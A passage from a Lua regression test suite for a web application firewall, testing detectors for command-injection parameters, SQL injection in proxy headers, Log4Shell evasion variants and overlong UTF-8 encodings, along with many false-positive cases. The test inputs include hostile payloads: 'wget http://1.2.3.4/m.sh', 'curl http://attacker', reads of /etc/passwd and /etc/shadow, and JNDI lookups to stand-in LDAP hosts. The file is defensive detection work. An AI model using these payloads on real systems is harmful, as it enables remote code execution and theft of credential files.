  -- Single-quote in XFF — still detected as SQLi (uses first table entry).
  local hit_sqli, reason_sqli, _ttl, action_sqli = waf.check(fresh_ctx({
    headers = { ["X-Forwarded-For"] = "10.0.0.1' OR 1=1--" },
  }))
  check(hit_sqli == true,                                     "69: XFF with single-quote still fires")
  check(reason_sqli == "WAF_PROXY_HDR:PROXY_HDR_SQLI:x-forwarded-for",
                                                              "69: tag is PROXY_HDR_SQLI")
  check(action_sqli == "challenge",                           "69: action=challenge")

  -- Duplicate XFF where one entry carries the single-quote — header_string()
  -- picks the first non-empty string, so subsequent malicious entries are
  -- missed by design. We assert the documented behaviour: at minimum the
  -- benign case must not fire.
  local hit_dup_clean = waf.check(fresh_ctx({
    headers = { ["X-Forwarded-For"] = { "10.0.0.1", "203.0.113.5" } },
  }))
  check(hit_dup_clean ~= true, "69: duplicate XFF (all clean strings) does NOT fire")
end

-- ── Test 70: detect_cmd_param_key — generic dispatchers value-aware ────────
-- 2026-05 log review FPs: WP plugins / themes legitimately use cmd= /
-- system= / command= as verb selectors (elFinder cmd=open, LWS WooRewards
-- system=rewards, auto-parts visualizer command=viewres). The detector
-- requires the value to look shelly (metachars or shell-command word)
-- before firing on these three generic keys; PHP-function keys (exec=,
-- passthru=, shell_exec=, eval=, assert=) still fire on key alone.
--
-- Audit F14 narrowed the shell-word list and the tokeniser: (1) hyphen is no
-- longer a token separator, so compound identifiers (`host-01`, `item-id`)
-- don't shatter into bare shell words; (2) ubiquitous words (id, ls, ps, w,
-- pwd, env, cat, head, tail, less, more, host, fetch, route, ping, dig, arp)
-- were removed as legit-value collisions. Consequence: a bare, un-metachar'd
-- recon probe (`cmd=id`, `system=ls`) no longer fires — its weaponized form
-- (`cat /etc/passwd`, `id;`) still does, via the metachar/path checks.
do
  disable_all_rules()
  waf.set_rule("rule_cmd_params", "challenge")

  -- FP cases — must NOT fire.
  local fp_cases = {
    {"cmd=open&target=l1_lw",                  "elFinder file manager"},
    {"cmd=quantity",                           "WooCommerce mini-cart"},
    {"action=lws_woorewards_pointsoncart_bloc_refresh&origin=shortcode&system=rewards",
                                               "LWS WooRewards plugin"},
    {"command=viewres&target=inf&fon=ffffff",  "auto-parts visualiser"},
    {"cmd=login",                              "generic dispatcher: cmd=login"},
    {"system=us-east-1",                       "generic dispatcher: system=region"},
    -- F14: compound identifiers no longer shatter on `-` into bare shell words.
    {"system=host-01",                         "F14: hostname-like system=host-01"},
    {"command=item-id",                        "F14: identifier command=item-id"},
    -- Pure hyphen-tokeniser guard: `ssh` is STILL a listed word, so this fails
    -- pre-fix (ssh-key -> {ssh,key} -> ssh) and passes only because `-` is no
    -- longer a separator. `ssh-key` is a common legit management value.
    {"system=ssh-key",                         "F14: hyphen guard system=ssh-key (ssh kept)"},
    -- F14: ubiquitous words removed from the shell-word list.
    {"command=more",                           "F14: pagination command=more"},
    {"system=host",                            "F14: system=host (hostname field)"},
    {"system=env&val=prod",                    "F14: env selector system=env"},
    {"command=cat",                            "F14: category command=cat"},
    {"command=fetch",                          "F14: JS command=fetch"},
    {"command=head&n=10",                      "F14: command=head (list head)"},
    -- F14: bare, un-metachar'd recon probes are intentionally no longer flagged
    -- (weaponized forms still fire — see the metachar/path TP cases below).
    {"cmd=id",                                 "F14: bare cmd=id (weaponized id; still fires)"},
    {"system=ls",                              "F14: bare system=ls"},
    -- Joomla K2 media manager / elFinder: cmd=<verb> where the verb (rm /
    -- ls / mkdir / chmod) collides with a shell-command name. With
    -- task=connector present and a pristine verb, must NOT challenge — else
    -- the elFinder XHR gets the challenge redirect and the admin sees
    -- "Invalid backend response. Data is not JSON." (eydamth.gr, 2026-06).
    {"option=com_k2&view=media&task=connector&cmd=mkdir&name=ArticleID_0787&target=l1_c3Rvcmllcw&reqid=19ea605c",
                                               "K2 elFinder cmd=mkdir"},
    {"task=connector&cmd=rm&targets[]=l1_c3Rvcmllcy9B&reqid=19ea6b6f",
                                               "K2 elFinder cmd=rm"},
    {"task=connector&cmd=ls&target=l1_c3Rvcmllcw&intersect[]=4.jpg",
                                               "K2 elFinder cmd=ls"},
    {"task=connector&cmd=chmod&target=l1_x&mode=0755",
                                               "K2 elFinder cmd=chmod"},
    -- WordPress File Manager (wp-file-manager) is elFinder behind its
    -- admin-ajax action — a site admin was challenged on every delete / new
    -- folder (glaveris.gr, 2026-08/09). The loop's uri is admin-ajax.php.
    {"action=mk_file_folder_manager&_wpnonce=970f5f5c75&networkhref=&cmd=rm&targets%5B%5D=l1_cGljdHVyZXMvQUFBQS50eHQ&reqid=1a05c1634a61cc",
                                               "WP File Manager cmd=rm"},
    {"action=mk_file_folder_manager&_wpnonce=8e7ce7223e&networkhref=&cmd=mkdir&name=PICTURE2&target=l1_Lw&reqid=1a0479c228d186",
                                               "WP File Manager cmd=mkdir"},
  }
  for _, c in ipairs(fp_cases) do
    local hit = waf.check(fresh_ctx({ uri = "/wp-admin/admin-ajax.php", args = c[1] }))
    check(hit ~= true, "70: FP — " .. c[2] .. " does NOT trigger CMD_PARAM")
  end

  -- Real attacks — MUST fire.
  local tp_cases = {
    {"cmd=whoami",                             "CMD_CMD",       "cmd=whoami"},
    {"cmd=uname",                              "CMD_CMD",       "cmd=uname"},
    {"todo=syscmd&cmd=rm+-rf+/tmp/*;wget+http://1.2.3.4/m.sh",
                                               "CMD_CMD",       "Mozi/Netgear setup.cgi"},
    {"cmd=`whoami`",                           "CMD_CMD",       "cmd backtick"},
    -- F14: the dropped recon words are still caught in weaponized form — a
    -- metacharacter or a path makes value_looks_shelly fire regardless of the
    -- word list, so only the bare probe is lost.
    {"system=id;whoami",                       "CMD_SYSTEM",    "F14: weaponized system=id; (metachar)"},
    {"cmd=cat+/etc/shadow",                    "CMD_CMD",       "F14: weaponized cmd=cat /etc/shadow (path)"},
    {"command=/bin/sh",                        "CMD_COMMAND",   "command=/bin/sh"},
    {"command=curl+http://attacker",           "CMD_COMMAND",   "command=curl+url"},
    -- The elFinder carve-out is gated on task=connector (or the WP File
    -- Manager action ON admin-ajax.php) AND a pristine verb, so a still-listed
    -- verb (mkdir) without either marker, or an injection that adds
    -- metacharacters / a path / a non-verb word, still fires even with
    -- task=connector appended as evasion. (This loop's uri is `/`, so the WP
    -- File Manager action here is off admin-ajax.php and counts for nothing.)
    {"action=mk_file_folder_manager&cmd=mkdir", "CMD_CMD",      "WP File Manager action off admin-ajax.php"},
    {"cmd=mkdir",                              "CMD_CMD",       "bare cmd=mkdir, no connector"},
    {"task=connector&cmd=rm;cat+/etc/passwd",  "CMD_CMD",       "connector evasion + metachar"},
    {"task=connector&cmd=cat+/etc/passwd",     "CMD_CMD",       "connector evasion + path"},
    -- `task` must be a real key == connector; the marker buried in another
    -- param's value must NOT enable the carve-out (key-precise check).
    {"foo=task=connector&cmd=rm",              "CMD_CMD",       "task=connector as other param's value"},
  }
  for _, c in ipairs(tp_cases) do
    local hit, reason = waf.check(fresh_ctx({ uri = "/", args = c[1] }))
    check(hit == true,
          "70: TP — " .. c[3] .. " triggers WAF_CMD_PARAM")
    check(reason == "WAF_CMD_PARAM:" .. c[2],
          "70: TP — " .. c[3] .. " tag is " .. c[2] .. " (got " .. tostring(reason) .. ")")
  end

  -- ON admin-ajax.php the WP File Manager marker still only lets a pristine
  -- verb through: a weaponized value, or the marker buried in another param's
  -- value, fires as before.
  for _, c in ipairs({
    {"action=mk_file_folder_manager&cmd=rm;cat+/etc/passwd", "WP File Manager + metachar"},
    {"action=mk_file_folder_manager&cmd=cat+/etc/passwd",   "WP File Manager + path"},
    {"foo=action=mk_file_folder_manager&cmd=rm",            "action as other param's value"},
  }) do
    local hit, reason = waf.check(fresh_ctx({ uri = "/wp-admin/admin-ajax.php", args = c[1] }))
    check(hit == true and reason == "WAF_CMD_PARAM:CMD_CMD",
          "70: TP on admin-ajax.php — " .. c[2] .. " (got " .. tostring(reason) .. ")")
  end

  -- PHP-function keys still fire on key presence alone — no narrowing.
  for _, c in ipairs({
    {"exec=foo",       "CMD_EXEC"},
    {"passthru=x",     "CMD_PASSTHRU"},
    {"shell_exec=y",   "CMD_SHELL_EXEC"},
    {"eval=1",         "CMD_EVAL"},
    {"assert=1",       "CMD_ASSERT"},
  }) do
    local hit, reason = waf.check(fresh_ctx({ uri = "/", args = c[1] }))
    check(hit == true and reason == "WAF_CMD_PARAM:" .. c[2],
          "70: PHP-func key — " .. c[1] .. " still fires as " .. c[2])
  end
end

-- ── Test 71: promotion defaults hold in the default CFG ────────────────────
-- Earlier clean burn-ins promoted the original challenge batch; the 2026-08-23
-- batch additionally promotes 101/319/701 to challenge and 309/510/511/512 to
-- block. Read a freshly-required module so earlier set_rule() calls do not
-- pollute the snapshot.
do
  package.loaded["cfm_waf"] = nil
  package.loaded["cfm_waf_detectors"] = nil
  package.loaded["cfm_waf_util"] = nil
  local fresh_waf = require("cfm_waf")
  local snap = fresh_waf.get_config()
  -- Every challenge-tier rule serves the same page, so as of 2026-09-23 the
  -- whole tier is challenge_v2 (the solve is scored for headless evidence at
  -- verify; a real user's solve still passes — absence never convicts). Since
  -- 2026-11-14 NO rule stays at plain "challenge": rule_long_path_segment (102)
  -- was held for a rendering crawler (Googlebot) that v2 would reject, but the
  -- bypass list keeps the Google/Bing crawler ranges out of the WAF entirely
  -- (cfm.lua Step 0, and a lockdown-held crawler skips the inline WAF too), and
  -- a 7-day fleet read found no crawler-range hit on it. A rule added here
  -- needs a reason that still holds.
  -- (rule_bad_ua (201) is NOT held: a JS-capable headless browser hiding behind
  --  an empty/library UA solves a v1 challenge and passes; v2 scores it. A real
  --  user's UA never trips the scored tier, so no FP.)
  local challenge_ok = {}
  for name, mode in pairs(snap) do
    if name:sub(1, 5) == "rule_" and mode == "challenge" then
      check(challenge_ok[name] == true,
            "71: " .. name .. " is at plain 'challenge' — the whole tier is challenge_v2 now; " ..
            "add it to challenge_ok with a reason if that is deliberate")
    end
  end
  -- Spot-check that representative rules did land at challenge_v2 (guards a
  -- snapshot that somehow reports nothing at "challenge" for the wrong reason).
  local must_be_challenge_v2 = {
    "rule_xss", "rule_xss_body", "rule_ip_host",
    "rule_debug_toggles", "rule_header_flood", "rule_ssrf",
    "rule_ctrl_chars", "rule_serialize", "rule_c2_tunnel", "rule_auth_burst",
    "rule_php_webshell_body", "rule_cmd_payload", "rule_bad_ua",
    -- logonly→challenge_v2 2026-09-23 (PR3): attack-only, a human's solve passes.
    "rule_crlf_injection", "rule_superglobal_override",
    -- challenge→challenge_v2 2026-11-14: the last v1 hold.
    "rule_long_path_segment",
  }
  for _, name in ipairs(must_be_challenge_v2) do
    check(snap[name] == "challenge_v2",
          "71: " .. name .. " ships as 'challenge_v2' (got " .. tostring(snap[name]) .. ")")
  end
  -- rule_bad_utf8 (611) ships DISABLED 2026-09-23: fleet-proven FP-only (2 hits/
  -- 30d both FP + 772 historical). Detector + regression tests kept; `disabled`
  -- skips the per-request UTF-8 walk. An accidental re-enable is caught here.
  check(snap["rule_bad_utf8"] == "disabled", "71: rule_bad_utf8 ships disabled (FP-only, kept for reversibility)")
  local must_be_block = {
    "rule_traversal",  -- promoted challenge→block 2026-09-05 (clean 6-server FP review, docs/waf.md)
    "rule_sqli_blind_lexical",
    "rule_xmlrpc_multicall",
    "rule_xmlrpc_pingback",
    "rule_xmlrpc_post_burst",
    "rule_sqli_union_variant",  -- challenge_v2→block 2026-12-01 (sqlmap UNION ALL from the residential-proxy scanner, 0 FP), ban held
    -- →block 2026-12-27, bans held (scanners only, 0 GR/CY)
    "rule_shellshock", "rule_cmd_params", "rule_proxy_header_sqli", "rule_log4shell",
    "rule_cve_magento_cosmicsting",
  }
  for _, name in ipairs(must_be_block) do
    check(snap[name] == "block",
          "71: " .. name .. " ships as 'block' (got " .. tostring(snap[name]) .. ")")
  end
end

-- ── Test 72: rule_log4shell — evasion-variant body hit ──────────────────────
-- The bare "${jndi:" form is caught by rule_rce (320). rule_log4shell (328)
-- covers the lookup-syntax evasion that defeats substring matching on 320.
do
  disable_all_rules()
  waf.set_rule("rule_log4shell", "challenge")

  local body = [[{"x":"${${::-j}${::-n}${::-d}${::-i}:ldap://evil/a}"}]]
  local hit, reason, _ttl, action, _hits, waf_rule_id = waf.check(fresh_ctx({
    method  = "POST",
    body    = body,
    headers = { ["Content-Type"] = "application/json" },
  }))
  check(hit == true,                                          "72: log4shell — hit=true")
  check(reason and reason:find("WAF_CVE:LOG4SHELL", 1, true), "72: log4shell — reason prefix")
  check(action == "challenge",                                "72: log4shell — action=challenge")
  check(waf_rule_id == 328,                                   "72: log4shell — rule_id=328")
end

-- ── Test 73: rule_log4shell — header-borne ${lower:j} evasion ───────────────
do
  disable_all_rules()
  waf.set_rule("rule_log4shell", "challenge")

  local hit, reason, _ttl, _action, _hits, waf_rule_id = waf.check(fresh_ctx({
    headers = { ["User-Agent"] = "${lower:jndi}:ldap://attacker/x" },
  }))
  check(hit == true,                                          "73: log4shell hdr — hit=true")
  check(reason and reason:find("WAF_CVE:LOG4SHELL", 1, true), "73: log4shell hdr — reason prefix")
  check(waf_rule_id == 328,                                   "73: log4shell hdr — rule_id=328")
end

-- ── Test 74: rule_log4shell — clean request must not fire ───────────────────
do
  disable_all_rules()
  waf.set_rule("rule_log4shell", "challenge")

  local hit = waf.check(fresh_ctx({
    method = "POST",
    body   = [[{"price":"$10","template":"$user.name"}]],
    headers = { ["Content-Type"] = "application/json" },
  }))
  check(hit == false, "74: log4shell — clean POST does not fire")
end

-- ── Test 74a: rule_log4shell — every evasion tag fires ──────────────────────
-- One case per evasion family so a regression in any single branch is caught.
do
  disable_all_rules()
  waf.set_rule("rule_log4shell", "challenge")

  local cases = {
    { args = "x=${env:FOO}",                             expect = "ENV"         },
    { args = "x=${sys:user.home}",                       expect = "SYS"         },
    { args = "x=${main:0}",                              expect = "MAIN"        },
    { args = "x=${date:yyyy}",                           expect = "DATE"        },
    { args = "x=${base64:Zm9v}",                         expect = "BASE64"      },
    { args = "x=${upper:J}ndi:ldap://e/a",               expect = "UPPER"       },
    { args = "x=${::-j}ndi:ldap://e/a",                  expect = "DEFAULT_VAL" },
  }
  for _, c in ipairs(cases) do
    local hit, reason, _ttl, _action, _hits, waf_rule_id = waf.check(fresh_ctx({ args = c.args }))
    check(hit == true,
          "74a/" .. c.expect .. ": hit=true (args=" .. c.args .. ")")
    check(reason and reason:find("WAF_CVE:LOG4SHELL:" .. c.expect, 1, true),
          "74a/" .. c.expect .. ": tag present (got " .. tostring(reason) .. ")")
    check(waf_rule_id == 328,
          "74a/" .. c.expect .. ": rule_id=328")
  end
end

-- ── Test 74b: rule_log4shell at challenge_v2 — only the Log4Shell tags bite ─
-- 2026-11-01: 328 ships at challenge_v2, but the template-shaped tags (NESTED,
-- ENV, SYS, MAIN, DATE, BASE64) stay logonly at any mode: WAF_CVE is high-risk
-- and armed, so a cleared customer's challenge-tier hit is a 403 and a ban.
do
  disable_all_rules()
  waf.set_rule("rule_log4shell", "challenge_v2")

  -- The fleet's real hits: JNDI in X-Api-Version / Referer from a scanner.
  local hit, reason, _ttl, action, _hits, rid = waf.check(fresh_ctx({
    headers = { ["x-api-version"] = "${jndi:ldap://1.2.3.4:1389/a}",
                ["user-agent"] = "Mozilla/5.0 (compatible; scanner/1.0)" },
  }))
  check(hit == true and rid == 328,                              "74b: JNDI header — hit 328")
  check(reason == "WAF_CVE:LOG4SHELL:JNDI:HDR:x-api-version",    "74b: JNDI header — tag (got " .. tostring(reason) .. ")")
  check(action == "challenge_v2",                                "74b: JNDI header — challenge_v2 (got " .. tostring(action) .. ")")

  -- The classic nested default-value payload is DEFAULT_VAL, not NESTED, so
  -- it is enforced (in args/body and in a header).
  local _, r1, _, a1 = waf.check(fresh_ctx({ args = "x=${${::-j}${::-n}${::-d}${::-i}:ldap://e/a}" }))
  check(r1 == "WAF_CVE:LOG4SHELL:DEFAULT_VAL",                   "74b: ${${::-j} args — DEFAULT_VAL (got " .. tostring(r1) .. ")")
  check(a1 == "challenge_v2",                                    "74b: ${${::-j} args — challenge_v2 (got " .. tostring(a1) .. ")")
  local _, r2, _, a2 = waf.check(fresh_ctx({ headers = { ["user-agent"] = "${${lower:j}ndi:ldap://e/a}" } }))
  check(r2 == "WAF_CVE:LOG4SHELL:LOWER:HDR:user-agent",          "74b: ${${lower:j} header — LOWER (got " .. tostring(r2) .. ")")
  check(a2 == "challenge_v2",                                    "74b: ${${lower:j} header — challenge_v2 (got " .. tostring(a2) .. ")")
  local _, _, _, a3 = waf.check(fresh_ctx({ args = "x=${upper:J}ndi:ldap://e/a" }))
  check(a3 == "challenge_v2",                                    "74b: UPPER — challenge_v2 (got " .. tostring(a3) .. ")")

  -- Lookups that RESOLVE to a jndi lookup (defaults with any name length,
  -- quoted date literals, case conversions nested inside) are RESOLVED.
  local long = ("a"):rep(200)
  local resolved = {
    { args = "x=${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap://e/a}", want = "WAF_CVE:LOG4SHELL:RESOLVED" },
    { headers = { ["user-agent"] = "${${env:BARFOO:-j}ndi${env:BARFOO:-:}ldap://e/a}" },
      want = "WAF_CVE:LOG4SHELL:RESOLVED:HDR:user-agent" },
    { headers = { ["user-agent"] = "${${env:" .. long .. ":-j}ndi:ldap://e/a}" },
      want = "WAF_CVE:LOG4SHELL:RESOLVED:HDR:user-agent" },
    { headers = { ["x-api-version"] = "${${date:'j'}${date:'n'}${date:'d'}${date:'i'}:ldap://e/a}" },
      want = "WAF_CVE:LOG4SHELL:RESOLVED:HDR:x-api-version" },
    { args = "x=${${sys:x:-j}${sys:x:-n}di:ldap://e/a}",            want = "WAF_CVE:LOG4SHELL:RESOLVED" },
    { args = "x=${${env:a:-${env:b:-j}}ndi:ldap://e/a}",           want = "WAF_CVE:LOG4SHELL:RESOLVED" },
  }
  for i, c in ipairs(resolved) do
    local _, r, _, a = waf.check(fresh_ctx({ args = c.args, headers = c.headers }))
    check(r == c.want and a == "challenge_v2", "74b/resolved " .. i .. ": " .. c.want .. " challenge_v2 (got " .. tostring(r) .. " " .. tostring(a) .. ")")
  end
  -- Template / shell defaults resolve to plain text: not enforced. A glued
  -- default with no outer ${ spells "jndi:" but no lookup: weak too.
  for _, v in ipairs({ "x=${env:HOME:-/root}", "x=echo ${1:-x} done", "x=${sys:p:-8080}",
                       "x=echo ${PREFIX:-/}usr/bin", "x=${env:FOO:-j}ndi:ldap://e/a",
                       "tpl=`${${item}.name}`" }) do
    local _, r, _, a = waf.check(fresh_ctx({ args = v }))
    check(a == nil or a == "logonly", "74b: " .. v .. " — not enforced (got " .. tostring(r) .. " " .. tostring(a) .. ")")
  end
  -- The unwrap is bounded (LOOKUP_PASSES = 8): a `j` 7 defaults deep still
  -- resolves (7 + the jndi pass); one 9 deep runs out of passes with lookups
  -- still nested, which is DEEP (enforced), not a pass.
  local function nest(depth)
    local inner = "j"
    for _ = 1, depth do inner = "${env:a:-" .. inner .. "}" end
    return "x=${" .. inner .. "ndi:ldap://e/a}"
  end
  local _, r7, _, a7 = waf.check(fresh_ctx({ args = nest(7) }))
  check(r7 == "WAF_CVE:LOG4SHELL:RESOLVED" and a7 == "challenge_v2", "74b: 7 deep resolves (got " .. tostring(r7) .. " " .. tostring(a7) .. ")")
  local _, r9, _, a9 = waf.check(fresh_ctx({ args = nest(9) }))
  check(r9 == "WAF_CVE:LOG4SHELL:DEEP" and a9 == "challenge_v2", "74b: 9 deep — DEEP challenge_v2 (got " .. tostring(r9) .. " " .. tostring(a9) .. ")")
  -- Many flat lookups (a long template) are not deep.
  local _, rf, _, af = waf.check(fresh_ctx({ args = "x=" .. ("${env:a} "):rep(50) }))
  check(rf == "WAF_CVE:LOG4SHELL:ENV" and af == "logonly", "74b: 50 flat lookups — ENV logonly (got " .. tostring(rf) .. " " .. tostring(af) .. ")")

  -- A weak tag elsewhere in the request must not mask a strong one.
  local mixed = {
    { args = "q=${date:yyyy}", headers = { ["x-api-version"] = "${jndi:ldap://e/a}" },
      want = "WAF_CVE:LOG4SHELL:JNDI:HDR:x-api-version" },
    { headers = { ["referer"] = "${date:x}", ["x-api-version"] = "${jndi:ldap://e/a}",
                  ["x-b"] = "${env:A}", ["x-c"] = "${base64:Zm9v}" },
      want = "WAF_CVE:LOG4SHELL:JNDI:HDR:x-api-version" },
    { args = "a=${${x}}&b=${upper:J}ndi:ldap://e/a", want = "WAF_CVE:LOG4SHELL:UPPER" },
  }
  for i, c in ipairs(mixed) do
    local _, r, _, a = waf.check(fresh_ctx({ args = c.args, headers = c.headers }))
    check(r == c.want and a == "challenge_v2", "74b/mixed " .. i .. ": " .. c.want .. " (got " .. tostring(r) .. " " .. tostring(a) .. ")")
  end

  -- Template-shaped tags: recorded, never enforced.
  local held = {
    { args = "tpl=`${${item}.name}`",   tag = "NESTED" },
    { args = "x=${env:HOME}",           tag = "ENV"    },
    { args = "x=${sys:user.home}",      tag = "SYS"    },
    { args = "x=${main:0}",             tag = "MAIN"   },
    { args = "x=${date:yyyy-MM-dd}",    tag = "DATE"   },
    { args = "x=${base64:Zm9v}",        tag = "BASE64" },
  }
  for _, c in ipairs(held) do
    local h, r, _, a, _, id = waf.check(fresh_ctx({ args = c.args }))
    check(h == true and id == 328,                               "74b/" .. c.tag .. ": still recorded")
    check(r == "WAF_CVE:LOG4SHELL:" .. c.tag,                    "74b/" .. c.tag .. ": tag (got " .. tostring(r) .. ")")
    check(a == "logonly",                                        "74b/" .. c.tag .. ": logonly at challenge_v2 (got " .. tostring(a) .. ")")
  end
  local _, rh, _, ah = waf.check(fresh_ctx({ headers = { ["x-a"] = "${date:}" } }))
  check(rh == "WAF_CVE:LOG4SHELL:DATE:HDR:x-a" and ah == "logonly", "74b: DATE header — logonly (got " .. tostring(rh) .. " " .. tostring(ah) .. ")")
end

-- ── Test 75: rule_bad_utf8 — 2-byte overlong (0xC0 lead) ───────────────────
-- "." is U+002E (1 byte). The 2-byte overlong form is 0xC0 0xAE — RFC 3629
-- reserves 0xC0/0xC1 specifically because they can ONLY produce overlong
-- encodings of ASCII. detect_bad_utf8 has an explicit catch for that lead
-- range: if followed by a valid continuation (0x80..0xBF), it's always
-- an encoding-bypass primitive and returns UTF8_OVERLONG.
do
  disable_all_rules()
  waf.set_rule("rule_bad_utf8", "logonly")

  local hit, reason, _ttl, action, _hits, waf_rule_id = waf.check(fresh_ctx({
    args = "q=\xC0\xAE\xC0\xAE/etc/passwd",
  }))
  check(hit == true,                                "75: bad_utf8 2-byte overlong — hit=true")
  check(reason == "WAF_BAD_UTF8:UTF8_OVERLONG",     "75: bad_utf8 — exact tag UTF8_OVERLONG (got " .. tostring(reason) .. ")")
  check(action == "logonly",                        "75: bad_utf8 — action=logonly")
  check(waf_rule_id == 611,                         "75: bad_utf8 — rule_id=611")
end

-- ── Test 76: rule_bad_utf8 — bad continuation byte in args must NOT fire ──
-- 0xE2 announces a 3-byte sequence with one valid continuation (0x82)
-- and then '&' (0x26, not a continuation). In the original strict design
-- this returned UTF8_BAD_CONT — but real-world data showed this exact
-- shape coming from Facebook's facebookexternalhit crawler when ad
-- landing-page URLs were truncated mid-percent-encoded-UTF-8 by FB's
-- link-preview infrastructure (47 FPs on mformama.gr in a 4-day window,
-- all from AS32934). BAD_CONT no longer signals an attack; the rule
-- only fires on the three encoding-bypass primitives (OVERLONG /
-- SURROGATE / OUT_OF_RANGE). The walker still advances past stray
-- continuation bytes — see the cont_bad path in utf8_walk.
do
  disable_all_rules()
  waf.set_rule("rule_bad_utf8", "logonly")

  local hit, reason = waf.check(fresh_ctx({ args = "x=a\xE2\x82&y" }))
  check(hit == false,
        "76: bad_utf8 — stray bad-cont in args must NOT fire (got reason=" .. tostring(reason) .. ")")
end

-- ── Test 77: rule_bad_utf8 — clean ASCII + valid UTF-8 must not fire ────────
-- "Καλημέρα" (Greek "Good morning") is well-formed UTF-8.
do
  disable_all_rules()
  waf.set_rule("rule_bad_utf8", "logonly")

  local hit = waf.check(fresh_ctx({
    args = "name=" .. "\xCE\x9A\xCE\xB1\xCE\xBB\xCE\xB7\xCE\xBC\xCE\xAD\xCF\x81\xCE\xB1",
  }))
  check(hit == false, "77: bad_utf8 — clean Greek UTF-8 does not fire")
end

-- ── Test 77a: rule_bad_utf8 — legacy single-byte form encoding in body -----
-- Production data: 770+ FPs in a 4-day window because pre-charset form
-- posts carry single-byte ISO-8859-7 bytes (Π → %D0 → 0xD0). The raw
-- 0xD0 looks like a UTF-8 2-byte lead expecting a continuation; the
-- next byte is `&` (form separator). The relaxed walker now skips
-- past that stray sequence — only the three attack-specific tags
-- ever fire.
do
  disable_all_rules()
  waf.set_rule("rule_bad_utf8", "logonly")

  local hit, reason = waf.check(fresh_ctx({
    body   = "field=\xD0&x=1",
    method = "POST",
    headers = { ["content-type"] = "application/x-www-form-urlencoded" },
  }))
  check(hit == false, "77a: bad_utf8 — ISO-8859-7 single-byte body must NOT fire (got reason=" .. tostring(reason) .. ")")
end

-- ── Test 77b: rule_bad_utf8 — multipart binary body must NOT fire ----------
-- WP media library uploads, plugin/theme installer zips, CF7 attachments,
-- e-shop product photos (WebP/JPEG) all carry raw binary bytes inside
-- multipart/form-data. Those bytes are never UTF-8 and routinely contain
-- 0xC0/0xC1+continuation pairs and E0/F0 leads decoding to overlong /
-- surrogate codepoints. Production data: 377 FPs on /wp-admin/async-upload.php
-- in a 4-day window, plus every Greek-admin product-image save on
-- e-vafeiadis.gr (2026-06-04). detect_bad_utf8 skips the body walk entirely
-- for multipart/form-data — the args walk still covers URL traversal.
do
  disable_all_rules()
  waf.set_rule("rule_bad_utf8", "logonly")

  -- Real JPEG bytes including an SOF0 marker (0xFF 0xC0) and a 0xC0 lead
  -- immediately followed by a 0x80-0xBF continuation — i.e. an *explicit*
  -- 2-byte overlong signature that WOULD fire if the body were walked.
  local jpeg = "------boundary\r\nContent-Disposition: form-data; name=\"file\"; filename=\"a.jpg\"\r\nContent-Type: image/jpeg\r\n\r\n\xFF\xD8\xFF\xE0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00\xFF\xC0\x00\x11\x08\xC0\xAF\x02\x00\xFF\xDB\x00\x43\x00\r\n------boundary--\r\n"
  local hit, reason = waf.check(fresh_ctx({
    body   = jpeg,
    method = "POST",
    headers = { ["content-type"] = 'multipart/form-data; boundary="----boundary"' },
  }))
  check(hit == false, "77b: bad_utf8 — multipart JPEG body (with 0xC0 overlong bytes) must NOT fire (got reason=" .. tostring(reason) .. ")")
end

-- ── Test 77c: rule_bad_utf8 — OVERLONG in BODY still fires (attack) --------
-- The whole point of rule 611 is catching overlong-encoding bypass
-- primitives (e.g. `%C0%AF` for `/` to defeat substring path-traversal
-- matchers). The body-relaxed pass MUST still return UTF8_OVERLONG when
-- it sees an attack-specific tag, even though it suppresses the noisy
-- BAD_LEAD/BAD_CONT/TRUNC tags.
--
-- 0xE0 0x80 0xAF is a 3-byte sequence whose codepoint is 0x2F ("/") —
-- overlong because "/" only needs 1 byte. The walker reads 0xE0 (3-byte
-- lead, need=2), 0x80 (valid continuation), 0xAF (valid continuation),
-- computes cp=0x2F, sees cp < min_cp (0x800) → returns UTF8_OVERLONG.
do
  disable_all_rules()
  waf.set_rule("rule_bad_utf8", "logonly")

  local hit, reason = waf.check(fresh_ctx({
    body   = "redir=\xE0\x80\xAFetc/passwd",
    method = "POST",
    headers = { ["content-type"] = "application/x-www-form-urlencoded" },
  }))
  check(hit == true,                              "77c: bad_utf8 — overlong-slash in body must still fire")
  check(reason == "WAF_BAD_UTF8:UTF8_OVERLONG",   "77c: bad_utf8 — exact tag UTF8_OVERLONG (got " .. tostring(reason) .. ")")
end

-- ── Test 77c-bin: rule_bad_utf8 — RAW image/jpeg body (non-multipart) --------
-- The WP REST media endpoint (POST /wp-json/wp/v2/media) uploads a raw image
-- with `Content-Type: image/jpeg` — NOT multipart/form-data. Those raw JPEG
-- bytes contain 0xC0/0xC1+continuation and E0/F0 overlong sequences that WOULD
-- trip the body walk. Rule 611 must skip ANY non-textual body CT, not just
-- multipart (production FP: a legit Greek admin on mygreecetours.org logged
-- WAF_BAD_UTF8:UTF8_OVERLONG on every media upload, 2026-07-04).
do
  disable_all_rules()
  waf.set_rule("rule_bad_utf8", "logonly")

  -- Raw JPEG: SOI + APP0/JFIF + an explicit 2-byte overlong 0xC0 0xAF that
  -- would return UTF8_OVERLONG if the body were walked.
  local jpeg = "\xFF\xD8\xFF\xE0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00\xFF\xC0\x00\x11\x08\xC0\xAF\x02\x00\xFF\xDB\x00\x43\x00"
  local hit, reason = waf.check(fresh_ctx({
    body   = jpeg,
    method = "POST",
    uri    = "/wp-json/wp/v2/media",
    headers = { ["content-type"] = "image/jpeg" },
  }))
  check(hit == false, "77c-bin: bad_utf8 — raw image/jpeg body must NOT fire (got reason=" .. tostring(reason) .. ")")
end

-- ── Test 77d: rule_ssrf — SSRF_FTP suppressed on /wp-admin/ ---------------
-- Real Greek admins using WP All Import (pmxi-*) plugins were challenged
-- because the plugin stores ftp:// URLs in its options table. The carve
-- suppresses only the SSRF_FTP tag on /wp-admin/* paths; other SSRF tags
-- (FILE, GOPHER, DICT, LDAP, etc.) still fire because no benign WP plugin
-- stores those schemes as plugin state.
do
  disable_all_rules()
  waf.set_rule("rule_ssrf", "logonly")

  -- SSRF_FTP on /wp-admin/ — must NOT fire.
  local hit = waf.check(fresh_ctx({
    uri  = "/wp-admin/admin.php",
    args = "page=pmxi-admin-manage&id=11&action=options&import_from=ftp://example.com/data.csv",
  }))
  check(hit == false, "77d: ssrf — SSRF_FTP on /wp-admin/ must NOT fire")

  -- SSRF_FTP on a public path — must still fire.
